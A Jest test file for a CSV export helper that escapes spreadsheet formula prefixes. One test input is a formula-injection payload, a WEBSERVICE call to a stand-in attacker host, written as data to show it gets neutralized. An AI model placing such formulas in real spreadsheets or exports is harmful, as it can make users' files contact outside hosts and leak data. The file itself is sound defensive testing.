import { describe, expect, it } from '@jest/globals';
import { csvCell } from './reports-csv';

describe('reports csv export', () => {
  it('neutralizes spreadsheet formulas before CSV quoting', () => {
    expect(csvCell('=WEBSERVICE("https://attacker.example/x")')).toBe(
      `"'=WEBSERVICE(""https://attacker.example/x"")"`,
    );
    expect(csvCell('+SUM(1,2)')).toBe(`"'+SUM(1,2)"`);
    expect(csvCell('-10')).toBe("'-10");
    expect(csvCell('@cmd')).toBe("'@cmd");
  });

  it('preserves ordinary CSV escaping', () => {
    expect(csvCell('plain')).toBe('plain');
    expect(csvCell('hello, world')).toBe('"hello, world"');
    expect(csvCell('a "quoted" value')).toBe('"a ""quoted"" value"');
  });
});
